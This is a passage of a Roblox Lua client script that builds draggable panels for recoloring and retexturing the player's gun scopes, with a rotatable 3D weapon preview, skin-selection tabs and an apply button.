	pTitle.TextXAlignment = Enum.TextXAlignment.Left

	local closeBtn = Instance.new("TextButton", panel)
	closeBtn.Position = UDim2.fromOffset(530, 8)
	closeBtn.Size = UDim2.fromOffset(28, 28)
	closeBtn.BackgroundColor3 = PALETTE.Turquoise
	closeBtn.Text = "X"
	closeBtn.TextColor3 = PALETTE.Teal
	closeBtn.Font = Enum.Font.GothamBold
	closeBtn.TextSize = 12
	closeBtn.BorderSizePixel = 0
	Instance.new("UICorner", closeBtn).CornerRadius = UDim.new(1, 0)
	local cStroke = Instance.new("UIStroke", closeBtn)
	cStroke.Color = PALETTE.White

	local viewport = Instance.new("ViewportFrame", panel)
	viewport.Position = UDim2.fromOffset(12, 43)
	viewport.Size = UDim2.fromOffset(310, 270)
	viewport.BackgroundColor3 = PALETTE.DeepTeal
	viewport.BorderSizePixel = 0
	viewport.Ambient = Color3.fromRGB(220, 240, 240)
	viewport.LightColor = PALETTE.White
	viewport.Active = true
	Instance.new("UICorner", viewport).CornerRadius = UDim.new(0, 12)
	local vStroke = Instance.new("UIStroke", viewport)
	vStroke.Color = PALETTE.Turquoise

	local world = Instance.new("WorldModel", viewport)
	local camera = Instance.new("Camera", viewport)
	camera.FieldOfView = 30
	viewport.CurrentCamera = camera

	local emptyText = Instance.new("TextLabel", viewport)
	emptyText.Size = UDim2.fromScale(1, 1)
	emptyText.BackgroundTransparency = 1
	emptyText.Text = "No gun found"
	emptyText.TextColor3 = PALETTE.White
	emptyText.Font = Enum.Font.Gotham
	emptyText.TextSize = 14

	local function updatePreviewCamera()
		if not previewModel or not previewModel.Parent then return end
		local cosPitch = math.cos(previewPitch)
		local direction = Vector3.new(
			math.sin(previewYaw) * cosPitch,
			math.sin(previewPitch),
			math.cos(previewYaw) * cosPitch
		)
		local camPos = previewCenter + direction * previewDistance
		camera.CFrame = CFrame.lookAt(camPos, previewCenter)
		camera.Focus = CFrame.new(previewCenter)
	end

	local function applyPreviewVisual(model, skinData)
		local tex = skinData and skinData.texture or "rbxassetid://81146047825758"
		local seq = skinData and (skinData.sequence or (skinData.color and ColorSequence.new(skinData.color))) or ColorSequence.new(PALETTE.Turquoise)

		for _, obj in ipairs(model:GetDescendants()) do
			if obj:IsA("MeshPart") then obj.TextureID = tex
			elseif obj:IsA("SpecialMesh") then obj.TextureId = tex
			elseif obj:IsA("Decal") or obj:IsA("Texture") then obj.Texture = tex
			elseif obj:IsA("SurfaceAppearance") then obj.ColorMap = tex
			elseif obj:IsA("Beam") or obj:IsA("Trail") or obj:IsA("ParticleEmitter") then obj.Color = seq
			end
		end
	end

	local function refreshDmelsPreview()
		world:ClearAllChildren()
		previewModel = nil
		emptyText.Visible = true
		emptyText.Text = "No gun found"

		local source = findActiveWeaponSource()
		if not source then return end

		local success = pcall(function()
			local prevArch = source.Archivable
			source.Archivable = true
			local clone = source:Clone()
			source.Archivable = prevArch

			local model = Instance.new("Model")
			clone.Parent = model

			for _, obj in ipairs(model:GetDescendants()) do
				if obj:IsA("LuaSourceContainer") or obj:IsA("Sound") then
					obj:Destroy()
				elseif obj:IsA("BasePart") then
					obj.Anchored = true
					obj.CanCollide = false
				end
			end

			applyPreviewVisual(model, selectedDmelsSkin and DMELS_SKINS[selectedDmelsSkin])
			model.Parent = world

			local cf, size = model:GetBoundingBox()
			local maxDim = math.max(size.X, size.Y, size.Z, 1)
			previewModel = model
			previewCenter = cf.Position
			baseDistance = maxDim * 2.15 + 0.5
			previewDistance = baseDistance
			updatePreviewCamera()
			emptyText.Visible = false
		end)

		if not success then
			emptyText.Text = "Preview unavailable"
			emptyText.Visible = true
		end
	end

	local function addTxt(val, x, y, w, h, sz, col)
		local l = Instance.new("TextLabel", panel)
		l.Position = UDim2.fromOffset(x, y)
		l.Size = UDim2.fromOffset(w, h)
		l.BackgroundTransparency = 1
		l.Text = val
		l.TextColor3 = col or PALETTE.White
		l.Font = Enum.Font.GothamBold
		l.TextSize = sz or 12
		l.TextXAlignment = Enum.TextXAlignment.Left
		return l
	end

	addTxt("Weapon Preview", 337, 48, 210, 25, 16, PALETTE.White)
	addTxt("Choose your Scope", 337, 78, 210, 20, 12, PALETTE.Turquoise)
	addTxt("Preview selection:", 337, 290, 210, 18, 11, PALETTE.White)
	local selLabel = addTxt("Damel's Scope (Default)", 337, 309, 220, 20, 12, PALETTE.Turquoise)

	local sBtns = {}
	for index, name in ipairs(SKIN_ORDER) do
		local col = index <= 4 and 0 or 1
		local row = (index - 1) % 4
		local x = 337 + col * 108
		local y = 108 + row * 39

		local skin = DMELS_SKINS[name]
		local circle = Instance.new("TextButton", panel)
		circle.Position = UDim2.fromOffset(x, y)
		circle.Size = UDim2.fromOffset(25, 25)
		circle.BackgroundColor3 = skin.color or PALETTE.Turquoise
		circle.BorderSizePixel = 0
		circle.Text = ""
		Instance.new("UICorner", circle).CornerRadius = UDim.new(1, 0)
		local cOut = Instance.new("UIStroke", circle)
		cOut.Color = PALETTE.White

		if skin.rainbow then
			local grad = Instance.new("UIGradient", circle)
			grad.Color = skin.sequence
			grad.Rotation = 45
		end

		local dispName = name == "Anonima" and "Anônima" or name
		local nLab = addTxt(dispName, x + 31, y + 2, 75, 22, 10, PALETTE.White)
		sBtns[name] = { btn = circle, out = cOut, lab = nLab, dName = dispName }

		circle.Activated:Connect(function()
			playClickSound()
			if selectedDmelsSkin == name then
				selectedDmelsSkin = nil
				selLabel.Text = "Damel's Scope (Default)"
			else
				selectedDmelsSkin = name
				selLabel.Text = dispName
			end
			for k, d in pairs(sBtns) do
				local isSel = selectedDmelsSkin == k
				d.lab.Text = d.dName .. (isSel and " ✓" or "")
				d.out.Color = isSel and PALETTE.Turquoise or PALETTE.White
				d.out.Thickness = isSel and 2 or 1
			end
			refreshDmelsPreview()
		end)
	end

	local applyBtn = Instance.new("TextButton", panel)
	applyBtn.Position = UDim2.fromOffset(337, 267)
	applyBtn.Size = UDim2.fromOffset(220, 35)
	applyBtn.BackgroundColor3 = PALETTE.Turquoise
	applyBtn.BorderSizePixel = 0
	applyBtn.Text = "APPLY TEXTURE"
	applyBtn.TextColor3 = PALETTE.Teal
	applyBtn.Font = Enum.Font.GothamBold
	applyBtn.TextSize = 13
	Instance.new("UICorner", applyBtn).CornerRadius = UDim.new(0, 12)

	applyBtn.Activated:Connect(function()
		playClickSound()
		customizerEnabled = true
		currentStyle = "Damel's Scope"

		local skin = selectedDmelsSkin and DMELS_SKINS[selectedDmelsSkin]
		local tex = skin and skin.texture or "rbxassetid://81146047825758"
		local icon = skin and skin.texture or "rbxassetid://81146047825758"
		local seq = skin and (skin.sequence or (skin.color and ColorSequence.new(skin.color))) or ColorSequence.new(PALETTE.Turquoise)

		activeDmelsSkinOverride = {
			texture = tex,
			icon = icon,
			sequence = seq
		}

		restoreShotSounds()
		restoreAll()

		local targets = {}
		if player.Character then
			for _, obj in ipairs(player.Character:GetChildren()) do
				if isGun(obj) then table.insert(targets, obj) end
			end
		end
		local backpack = player:FindFirstChild("Backpack")
		if backpack then
			for _, obj in ipairs(backpack:GetChildren()) do
				if isGun(obj) then table.insert(targets, obj) end
			end
		end
		local disp = findNearestDisplay()
		if disp then table.insert(targets, disp) end

		for _, t in ipairs(targets) do
			applyDmelsOverrideToTarget(t)
		end

		if refreshPreview then refreshPreview() end

		applyBtn.Text = "APPLIED!"
		task.delay(1.5, function()
			if applyBtn and applyBtn.Parent then applyBtn.Text = "APPLY TEXTURE" end
		end)
	end)

	local refBtn = Instance.new("TextButton", panel)
	refBtn.Position = UDim2.fromOffset(12, 322)
	refBtn.Size = UDim2.fromOffset(310, 32)
	refBtn.BackgroundColor3 = PALETTE.White
	refBtn.BorderSizePixel = 0
	refBtn.Text = "REFRESH PREVIEW"
	refBtn.TextColor3 = PALETTE.Teal
	refBtn.Font = Enum.Font.GothamBold
	refBtn.TextSize = 12
	Instance.new("UICorner", refBtn).CornerRadius = UDim.new(0, 12)
	local rStroke = Instance.new("UIStroke", refBtn)
	rStroke.Color = PALETTE.Turquoise
	refBtn.Activated:Connect(function()
		playClickSound()
		refreshDmelsPreview()
	end)

	viewport.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			mouseDragging = true
			lastMousePosition = input.Position
		end
	end)

	UIS.InputChanged:Connect(function(input)
		if not panel.Visible or not mouseDragging then return end
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			if lastMousePosition then
				local delta = input.Position - lastMousePosition
				previewYaw = previewYaw - delta.X * 0.009
				previewPitch = math.clamp(previewPitch + delta.Y * 0.009, math.rad(-85), math.rad(85))
				updatePreviewCamera()
			end
			lastMousePosition = input.Position
		end
	end)

	UIS.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			mouseDragging = false
			lastMousePosition = nil
		end
	end)

	local function makeDrag(handle, target)
		local dragging, dragStart, startPos
		handle.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				dragging = true
				dragStart = input.Position
				startPos = target.Position
			end
		end)
		UIS.InputChanged:Connect(function(input)
			if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
				local delta = input.Position - dragStart
				target.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
			end
		end)
		UIS.InputEnded:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				dragging = false
			end
		end)
	end

	makeDrag(dragHandle, panel)
	makeDrag(dmelsBtn, dmelsBtn)

	dmelsBtn.Activated:Connect(function()
		playClickSound()
		panel.Visible = not panel.Visible
		if panel.Visible then refreshDmelsPreview() end
	end)

	closeBtn.Activated:Connect(function()
		playClickSound()
		panel.Visible = false
	end)

	openDmelsPanel = function()
		dmelsBtn.Visible = true
		panel.Visible = true
		refreshDmelsPreview()
	end
end

initDmels3DSystem()

--========================================================
-- MAIN GUI (5 ROUNDED TABS + CUSTOM TEXTURE & BEAM PANEL + CENTER DRAGGABLE OPEN BUTTON)
--========================================================

local oldGui = PlayerGui:FindFirstChild("TestPanelGui")
if oldGui then oldGui:Destroy() end

local gui = Instance.new("ScreenGui")
gui.Name = "TestPanelGui"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 50
gui.Parent = PlayerGui

-- Botão de abrir aparece no centro da tela ao esconder o painel e é arrastável
local openButton = Instance.new("ImageButton")
openButton.Name = "OpenPanelButton"
openButton.AnchorPoint = Vector2.new(0.5, 0.5)
openButton.Size = UDim2.fromOffset(62, 62)
openButton.Position = UDim2.new(0.5, 0, 0.5, 0)
openButton.BackgroundColor3 = PALETTE.Teal
openButton.BorderSizePixel = 0
openButton.Image = OPEN_IMAGE
openButton.ScaleType = Enum.ScaleType.Crop
openButton.Active = true
openButton.ZIndex = 25
openButton.Parent = gui
Instance.new("UICorner", openButton).CornerRadius = UDim.new(1, 0)

local openStroke = Instance.new("UIStroke")
openStroke.Color = PALETTE.Turquoise
openStroke.Thickness = 3
openStroke.Parent = openButton

local PANEL_WIDTH = 320
local PANEL_HEIGHT = 425
local PREVIEW_WIDTH = 230
local PREVIEW_HEIGHT = 305
local PREVIEW_GAP = 8

local main = Instance.new("ImageLabel")
main.Name = "MainLayoutPanel"
main.AnchorPoint = Vector2.new(0.5, 0.5)
main.Position = UDim2.new(0.5, PREVIEW_WIDTH * 0.5, 0.5, 0)
main.Size = UDim2.fromOffset(PANEL_WIDTH, PANEL_HEIGHT)
main.BackgroundColor3 = PALETTE.Teal
main.BackgroundTransparency = 0.08
main.BorderSizePixel = 0
main.Image = LAYOUT_IMAGE
main.ImageTransparency = 0.25
main.ScaleType = Enum.ScaleType.Stretch
main.Visible = false
main.Active = true
main.ZIndex = 3
main.Parent = gui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 18)

local mainStroke = Instance.new("UIStroke", main)
mainStroke.Color = PALETTE.Turquoise
mainStroke.Thickness = 2

local mainScale = Instance.new("UIScale")
mainScale.Scale = 0.2
mainScale.Parent = main

local previewPanel = Instance.new("Frame")
previewPanel.Name = "AttachedLeftPreview"
previewPanel.Size = UDim2.fromOffset(PREVIEW_WIDTH, PREVIEW_HEIGHT)
previewPanel.Position = UDim2.fromOffset(-PREVIEW_WIDTH - PREVIEW_GAP, (PANEL_HEIGHT - PREVIEW_HEIGHT) * 0.5)
previewPanel.BackgroundColor3 = PALETTE.Teal
previewPanel.BackgroundTransparency = 0.10
previewPanel.BorderSizePixel = 0
previewPanel.Active = true
previewPanel.ZIndex = 3
previewPanel.Parent = main
Instance.new("UICorner", previewPanel).CornerRadius = UDim.new(0, 16)

local panelStroke = Instance.new("UIStroke", previewPanel)
panelStroke.Color = PALETTE.Turquoise
panelStroke.Thickness = 2

local pHeader = Instance.new("Frame", previewPanel)
pHeader.Size = UDim2.new(1, 0, 0, 28)
pHeader.BackgroundColor3 = PALETTE.DeepTeal
pHeader.BackgroundTransparency = 0.15
pHeader.BorderSizePixel = 0
pHeader.ZIndex = 4
Instance.new("UICorner", pHeader).CornerRadius = UDim.new(0, 14)

local pHeaderTitle = Instance.new("TextLabel", pHeader)
pHeaderTitle.Position = UDim2.fromOffset(10, 0)
pHeaderTitle.Size = UDim2.new(1, -34, 1, 0)
pHeaderTitle.BackgroundTransparency = 1
pHeaderTitle.Text = "3D PREVIEW (3:4)"
pHeaderTitle.TextColor3 = WHITE
pHeaderTitle.Font = Enum.Font.GothamBold
pHeaderTitle.TextSize = 11
pHeaderTitle.TextXAlignment = Enum.TextXAlignment.Left
pHeaderTitle.ZIndex = 5

local refreshBtn = Instance.new("TextButton", pHeader)
refreshBtn.Position = UDim2.new(1, -24, 0, 5)
refreshBtn.Size = UDim2.fromOffset(18, 18)
refreshBtn.BackgroundColor3 = PALETTE.Turquoise
refreshBtn.Text = "↻"
refreshBtn.TextColor3 = PALETTE.Teal
refreshBtn.Font = Enum.Font.GothamBold
refreshBtn.TextSize = 12
refreshBtn.BorderSizePixel = 0
refreshBtn.ZIndex = 7
Instance.new("UICorner", refreshBtn).CornerRadius = UDim.new(1, 0)

local pViewport = Instance.new("ViewportFrame", previewPanel)
pViewport.Position = UDim2.fromOffset(10, 36)
pViewport.Size = UDim2.fromOffset(PREVIEW_WIDTH - 20, PREVIEW_HEIGHT - 46)
pViewport.BackgroundColor3 = PALETTE.DeepTeal
pViewport.BackgroundTransparency = 0.15
pViewport.BorderSizePixel = 0
pViewport.Ambient = Color3.fromRGB(220, 240, 240)
pViewport.LightColor = WHITE
pViewport.Active = true
pViewport.ZIndex = 4
Instance.new("UICorner", pViewport).CornerRadius = UDim.new(0, 12)

local bowBorderOverlay = Instance.new("ImageLabel")
bowBorderOverlay.Name = "BowBorder3x4Overlay"
bowBorderOverlay.AnchorPoint = Vector2.new(0.5, 0.5)
bowBorderOverlay.Size = UDim2.new(1.06, 0, 1.06, 0)
bowBorderOverlay.Position = UDim2.fromScale(0.5, 0.5)
bowBorderOverlay.BackgroundTransparency = 1
bowBorderOverlay.BorderSizePixel = 0
bowBorderOverlay.Image = PREVIEW_BOW_BORDER_IMAGE
bowBorderOverlay.ScaleType = Enum.ScaleType.Stretch
bowBorderOverlay.ImageTransparency = 0.02
bowBorderOverlay.Active = false
bowBorderOverlay.ZIndex = 6
bowBorderOverlay.Parent = previewPanel
Instance.new("UICorner", bowBorderOverlay).CornerRadius = UDim.new(0, 16)

local pWorld = Instance.new("WorldModel", pViewport)
local pCamera = Instance.new("Camera", pViewport)
pCamera.FieldOfView = 35
pViewport.CurrentCamera = pCamera

local emptyLabel = Instance.new("TextLabel", pViewport)
emptyLabel.Size = UDim2.fromScale(1, 1)
emptyLabel.BackgroundTransparency = 1
emptyLabel.Text = "No gun found"
emptyLabel.TextColor3 = PALETTE.White
emptyLabel.Font = Enum.Font.Gotham
emptyLabel.TextSize = 13
emptyLabel.ZIndex = 5

local wModel
local wCenter = Vector3.zero
local wYaw = math.rad(45)
local wPitch = math.rad(12)
local wDistance = 3
local isRotating = false
local lastRotatePos

local function updateWeaponPreviewCamera()
	if not wModel or not wModel.Parent then return end
	local cosPitch = math.cos(wPitch)
	local dir = Vector3.new(
		math.sin(wYaw) * cosPitch,
		math.sin(wPitch),
		math.cos(wYaw) * cosPitch
	)
	pCamera.CFrame = CFrame.lookAt(wCenter + dir * wDistance, wCenter)
	pCamera.Focus = CFrame.new(wCenter)
end

local function applyStyleToWeaponPreview(model)
	if not customizerEnabled or currentStyle == "Normal" then return end

	if currentStyle == "Damel's Scope" and activeDmelsSkinOverride then
		for _, obj in ipairs(model:GetDescendants()) do
			if not isDecorationPart(obj) then
				if obj:IsA("MeshPart") then
					pcall(function() obj.TextureID = activeDmelsSkinOverride.texture end)
				elseif obj:IsA("SpecialMesh") then
					pcall(function() obj.TextureId = activeDmelsSkinOverride.texture end)
				elseif obj:IsA("Decal") or obj:IsA("Texture") then
					pcall(function() obj.Texture = activeDmelsSkinOverride.texture end)
				elseif obj:IsA("SurfaceAppearance") then
					pcall(function() obj.ColorMap = activeDmelsSkinOverride.texture end)
				elseif obj:IsA("Beam") or obj:IsA("Trail") or obj:IsA("ParticleEmitter") then
					pcall(function() obj.Color = activeDmelsSkinOverride.sequence end)
				end
			end
		end
		return
	end

	local textureId = TEXTURES[currentStyle]
	local color = EFFECT_COLORS[currentStyle]
	local specialCfg = SPECIAL_SCOPE_CONFIGS[currentStyle]
	local asset = textureId and ("rbxassetid://" .. textureId) or nil

	for _, obj in ipairs(model:GetDescendants()) do
		if not isDecorationPart(obj) then
			if currentStyle == "OblivionScope" and obj:IsA("SpecialMesh") then
				pcall(function() obj.MeshId = OBLIVION_CONFIG.Mesh end)
			end

			if asset then
				if obj:IsA("MeshPart") then
					pcall(function() obj.TextureID = asset end)
				elseif obj:IsA("SpecialMesh") then
					pcall(function() obj.TextureId = asset end)
				elseif obj:IsA("Decal") or obj:IsA("Texture") then
					pcall(function() obj.Texture = asset end)
				elseif obj:IsA("SurfaceAppearance") then
					pcall(function() obj.ColorMap = asset end)
				end
			end

			if color and obj:IsA("BasePart") and not specialCfg and currentStyle ~= "Frostbite" then
				pcall(function() obj.Color = color end)
			end

			if obj:IsA("Beam") or obj:IsA("Trail") or obj:IsA("ParticleEmitter") then
				if currentStyle == "Frostbite" then
					pcall(function() obj.Color = FROSTBITE_BEAM_COLOR end)
				elseif isChainPulseStyle(currentStyle) then
					pcall(function() obj.Color = getChainPulseBeamSequence(currentStyle) end)
				elseif currentStyle == "OblivionScope" then
					pcall(function() obj.Color = OBLIVION_CONFIG.Beam.Color end)
				elseif specialCfg and specialCfg.BeamTexture then
					pcall(function()
						obj.Color = ColorSequence.new(WHITE)
						obj.Texture = specialCfg.BeamTexture
					end)
				else
					local specialSeq = MMS_BEAM_COLORS[currentStyle] or KITTY_BEAM_COLORS[currentStyle] or PAW_BEAM_COLORS[currentStyle]
					pcall(function() obj.Color = specialSeq or ColorSequence.new(color or WHITE) end)
				end
			end
		end
	end

	if color and not specialCfg and currentStyle ~= "Frostbite" then
		applyGradient(model, color)
	end
end

refreshPreview = function()
	pWorld:ClearAllChildren()
	wModel = nil
	emptyLabel.Visible = true
	emptyLabel.Text = "No gun found"

	local source = findActiveWeaponSource()
	if not source then return end

	local ok = pcall(function()
		local prevArch = source.Archivable
		source.Archivable = true
		local clone = source:Clone()
		source.Archivable = prevArch

		local model = Instance.new("Model")
		clone.Parent = model

		for _, obj in ipairs(model:GetDescendants()) do
			if obj:IsA("LuaSourceContainer") or obj:IsA("Sound") then
				obj:Destroy()
			elseif obj:IsA("BasePart") then
				obj.Anchored = true
				obj.CanCollide = false
			end
		end

		applyStyleToWeaponPreview(model)
		model.Parent = pWorld

		local cf, size = model:GetBoundingBox()
		local maxDim = math.max(size.X, size.Y, size.Z, 1)

		wModel = model
		wCenter = cf.Position
		wDistance = maxDim * 2.15
		updateWeaponPreviewCamera()
		emptyLabel.Visible = false
	end)

	if not ok then
		emptyLabel.Text = "Preview unavailable"
		emptyLabel.Visible = true
	end
end

refreshBtn.Activated:Connect(function()
	playClickSound()
	refreshPreview()
end)

pViewport.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		isRotating = true
		lastRotatePos = input.Position
	end
end)

UIS.InputChanged:Connect(function(input)
	if isRotating and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
		if lastRotatePos then
			local delta = input.Position - lastRotatePos
			wYaw -= delta.X * 0.01
			wPitch = math.clamp(wPitch + delta.Y * 0.01, math.rad(-85), math.rad(85))
			updateWeaponPreviewCamera()
		end
		lastRotatePos = input.Position
	end
end)

UIS.InputEnded:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		isRotating = false
		lastRotatePos = nil
	end
end)

local header = Instance.new("Frame")
header.Size = UDim2.new(1, 0, 0, 48)
header.BackgroundColor3 = PALETTE.DeepTeal
header.BackgroundTransparency = 0.2
header.BorderSizePixel = 0
header.Active = true
header.ZIndex = 5
header.Parent = main
Instance.new("UICorner", header).CornerRadius = UDim.new(0, 16)

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, -60, 1, 0)
title.Position = UDim2.fromOffset(14, 0)
title.BackgroundTransparency = 1
title.Text = "RECOLOR SCOPE"
title.TextColor3 = PALETTE.White
title.TextSize = 15
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = header

local closeButton = Instance.new("TextButton")
closeButton.Size = UDim2.fromOffset(26, 26)
closeButton.Position = UDim2.new(1, -36, 0.5, -13)
closeButton.BackgroundColor3 = PALETTE.Turquoise
closeButton.Text = "×"
closeButton.TextColor3 = PALETTE.Teal
closeButton.TextSize = 20
closeButton.BorderSizePixel = 0
closeButton.ZIndex = 7
closeButton.Parent = header
Instance.new("UICorner", closeButton).CornerRadius = UDim.new(1, 0)

local content = Instance.new("Frame")
content.Position = UDim2.fromOffset(12, 54)
content.Size = UDim2.new(1, -24, 1, -62)
content.BackgroundTransparency = 1
content.ZIndex = 5
content.Parent = main

local contentLayout = Instance.new("UIListLayout")
contentLayout.Padding = UDim.new(0, 5)
contentLayout.SortOrder = Enum.SortOrder.LayoutOrder
contentLayout.Parent = content

local buttonCycle = {
	PALETTE.Turquoise,
	PALETTE.White,
	PALETTE.BrightTurquoise
}

local function makeButton(text, parent, height, forcedColor, radiusPx)
	local button = Instance.new("TextButton")
	button.Size = UDim2.new(1, 0, 0, height or 26)
	local bgCol = forcedColor or PALETTE.White
	button.BackgroundColor3 = bgCol
	button.BackgroundTransparency = 0.05
	button.BorderSizePixel = 0
	button.Text = text
	button.TextColor3 = (bgCol == PALETTE.White or bgCol == PALETTE.Turquoise or bgCol == PALETTE.BrightTurquoise) and PALETTE.Teal or PALETTE.White
	button.TextSize = 11
	button.ZIndex = 6
	button.Parent = parent
	Instance.new("UICorner", button).CornerRadius = UDim.new(0, radiusPx or 14)
	local bStroke = Instance.new("UIStroke")
	bStroke.Color = PALETTE.White
	bStroke.Thickness = 1
	bStroke.Parent = button
	return button
end

-- 1. Botão Gun Customizer ON / OFF
local toggleButton = makeButton("CUSTOMIZER: ON", content, 25, PALETTE.Turquoise, 14)
toggleButton.LayoutOrder = 1

-- 2. Botão Custom Texture & Beam Panel logo abaixo do Gun Customizer ON / OFF
local openBeamPanelBtn = makeButton("CUSTOM TEXTURE & BEAM PANEL", content, 25, PALETTE.White, 14)
openBeamPanelBtn.LayoutOrder = 2

-- 3. Botão Normal Restore
local normalButton = makeButton("NORMAL — RESTORE", content, 23, PALETTE.BrightTurquoise, 14)
normalButton.LayoutOrder = 3

-- 4. 5 Abas com bordas bem arredondadas (sem rolagem horizontal)
local tabGrid = Instance.new("Frame")
tabGrid.Name = "RoundedTabButtons"
tabGrid.Size = UDim2.new(1, 0, 0, 48)
tabGrid.BackgroundTransparency = 1
tabGrid.BorderSizePixel = 0
tabGrid.LayoutOrder = 4
tabGrid.ZIndex = 6
tabGrid.Parent = content

local tabGridLayout = Instance.new("UIGridLayout")
tabGridLayout.CellPadding = UDim2.fromOffset(4, 4)
tabGridLayout.FillDirectionMaxCells = 3
tabGridLayout.SortOrder = Enum.SortOrder.LayoutOrder
tabGridLayout.Parent = tabGrid

local function syncTabGridSizes()
	local totalW = math.max(tabGrid.AbsoluteSize.X, 120)
	local cellW = math.floor((totalW - 8) / 3)
	tabGridLayout.CellSize = UDim2.fromOffset(cellW, 22)
end
syncTabGridSizes()
tabGrid:GetPropertyChangedSignal("AbsoluteSize"):Connect(syncTabGridSizes)

local tabButtons = {}
local tabDefinitions = {
	{key = "MATRIX", label = "Matrix / Void"},
	{key = "GINGER", label = "Ginger"},
	{key = "HARV", label = "Harvester"},
	{key = "PAW", label = "Power Scope"},
	{key = "KITTY", label = "Kitty Scope"},
	{key = "MMS", label = "MMS Scopes"}
}

for index, def in ipairs(tabDefinitions) do
	local button = Instance.new("TextButton")
	button.Name = def.key .. "Tab"
	button.Text = def.label
	local tabCol = buttonCycle[((index - 1) % #buttonCycle) + 1]
	button.BackgroundColor3 = tabCol
	button.BorderSizePixel = 0
	button.TextColor3 = PALETTE.Teal
	button.TextSize = 10
	button.LayoutOrder = index
	button.ZIndex = 6
	button.Parent = tabGrid
	Instance.new("UICorner", button).CornerRadius = UDim.new(1, 0)
	local tStroke = Instance.new("UIStroke")
	tStroke.Color = PALETTE.White
	tStroke.Thickness = 1
	tStroke.Parent = button
	tabButtons[def.key] = button
end

-- 5. Busca
local search = Instance.new("TextBox")
search.Size = UDim2.new(1, 0, 0, 25)
search.BackgroundColor3 = PALETTE.White
search.BackgroundTransparency = 0.05
search.BorderSizePixel = 0
search.PlaceholderText = "Search textures..."
search.PlaceholderColor3 = PALETTE.Teal
search.Text = ""
search.TextColor3 = PALETTE.Teal
search.TextSize = 11
search.ClearTextOnFocus = false
search.LayoutOrder = 5
search.ZIndex = 6
search.Parent = content
Instance.new("UICorner", search).CornerRadius = UDim.new(1, 0)

-- 6. Lista de texturas da aba selecionada
local scroll = Instance.new("ScrollingFrame")
scroll.Size = UDim2.new(1, 0, 0, 126)
scroll.BackgroundColor3 = PALETTE.DeepTeal
scroll.BackgroundTransparency = 0.35
scroll.BorderSizePixel = 0
scroll.ScrollBarThickness = 3
scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
scroll.ScrollBarImageColor3 = PALETTE.Turquoise
scroll.LayoutOrder = 6
scroll.ZIndex = 6
scroll.Parent = content
Instance.new("UICorner", scroll).CornerRadius = UDim.new(0, 14)

local listLayout = Instance.new("UIListLayout")
listLayout.Padding = UDim.new(0, 4)
listLayout.SortOrder = Enum.SortOrder.LayoutOrder
listLayout.Parent = scroll

local padding = Instance.new("UIPadding")
padding.PaddingTop = UDim.new(0, 5)
padding.PaddingBottom = UDim.new(0, 5)
padding.PaddingLeft = UDim.new(0, 5)
padding.PaddingRight = UDim.new(0, 5)
padding.Parent = scroll

local status = Instance.new("TextLabel")
status.Size = UDim2.new(1, 0, 0, 15)
status.BackgroundTransparency = 1
status.Text = "Ready"
status.TextColor3 = PALETTE.White
status.TextSize = 10
status.LayoutOrder = 7
status.ZIndex = 6
status.Parent = content

local creditsLabel = Instance.new("TextLabel")
creditsLabel.Name = "CreditsLabel"
creditsLabel.Size = UDim2.new(1, 0, 0, 14)
creditsLabel.BackgroundTransparency = 1
creditsLabel.Text = "Credits by: antonmvtwin, 8_a2o4,kywsam2"
creditsLabel.TextColor3 = PALETTE.Turquoise
creditsLabel.TextSize = 9
creditsLabel.LayoutOrder = 8
creditsLabel.ZIndex = 6
creditsLabel.Parent = content

--========================================================
-- CUSTOM TEXTURE & BEAM PANEL (custom_texture_beam_panel)
--========================================================

local customBeamPanel = Instance.new("Frame")
customBeamPanel.Name = "CustomTextureBeamPanel"
customBeamPanel.AnchorPoint = Vector2.new(0.5, 0.5)
customBeamPanel.Position = UDim2.fromScale(0.5, 0.5)
customBeamPanel.Size = UDim2.fromOffset(310, 355)
customBeamPanel.BackgroundColor3 = PALETTE.Teal
customBeamPanel.BackgroundTransparency = 0.05
customBeamPanel.BorderSizePixel = 0
customBeamPanel.Visible = false
customBeamPanel.Active = true
customBeamPanel.ZIndex = 30
customBeamPanel.Parent = gui
Instance.new("UICorner", customBeamPanel).CornerRadius = UDim.new(0, 18)

local cbStroke = Instance.new("UIStroke", customBeamPanel)
cbStroke.Color = PALETTE.Turquoise
cbStroke.Thickness = 2

local cbHeader = Instance.new("Frame", customBeamPanel)
cbHeader.Size = UDim2.new(1, 0, 0, 38)
cbHeader.BackgroundColor3 = PALETTE.DeepTeal
cbHeader.BorderSizePixel = 0
cbHeader.Active = true
cbHeader.ZIndex = 31
Instance.new("UICorner", cbHeader).CornerRadius = UDim.new(0, 16)

local cbTitle = Instance.new("TextLabel", cbHeader)
cbTitle.Position = UDim2.fromOffset(12, 0)
cbTitle.Size = UDim2.new(1, -46, 1, 0)
cbTitle.BackgroundTransparency = 1
cbTitle.Text = "CUSTOM TEXTURE & BEAM"
cbTitle.TextColor3 = PALETTE.White
cbTitle.Font = Enum.Font.GothamBold
cbTitle.TextSize = 13
cbTitle.TextXAlignment = Enum.TextXAlignment.Left
cbTitle.ZIndex = 32

local cbClose = Instance.new("TextButton", cbHeader)
cbClose.Position = UDim2.new(1, -32, 0.5, -12)
